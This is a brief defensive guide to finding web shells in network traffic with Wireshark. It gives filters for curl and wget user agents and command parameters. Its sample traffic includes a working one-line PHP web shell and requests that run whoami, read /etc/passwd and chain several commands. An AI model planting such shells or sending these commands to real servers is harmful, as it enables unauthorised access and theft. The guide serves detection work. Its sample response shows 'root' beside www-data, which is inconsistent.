# Network Traffic Analysis for Web Shells

## Wireshark Filters

```
# Find all HTTP requests
http

# PHP file requests
http.request.uri contains ".php"

# POST requests
http.request.method == "POST"

# Suspicious User-Agents
http.user_agent contains "curl"
http.user_agent contains "wget"

# Command parameters
http.request.uri contains "cmd="
http.request.uri contains "exec="

# Uploads
http.request.method == "POST" && http.request.uri contains "upload"

# Responses with data
http.response.code == 200 && http.response.body.len > 5000
```

## What to Look For

### Upload Request

```
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/x-php

<?php system($_GET['cmd']); ?>
------WebKitFormBoundary--
```

**Indicators:**
- POST to upload endpoint
- multipart/form-data content
- PHP file in payload
- system() execution function

### Shell Execution Request

```
GET /uploads/shell.php?cmd=whoami HTTP/1.1
User-Agent: curl/7.68.0
```

**Indicators:**
- GET to .php file in uploads
- cmd parameter (URL encoded)
- curl/wget User-Agent
- Repeated requests

### Web Server Response

```
HTTP/1.1 200 OK
Content-Length: 234

root
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Following HTTP Streams

**Right-click packet → Follow → HTTP Stream**

Shows complete request and response, helpful for:
- Seeing shell code
- Observing command output
- Understanding attack flow

## Common Payload Observations

**Base64 Encoded:**
```
GET /shell.php?cmd=d2hvYW1p
Decoded: whoami
```

**URL Encoded:**
```
GET /shell.php?cmd=cat%20/etc/passwd
Decoded: cat /etc/passwd
```

**Multiple Commands:**
```
GET /shell.php?cmd=id;whoami;pwd
Executes: id, whoami, pwd in sequence
```

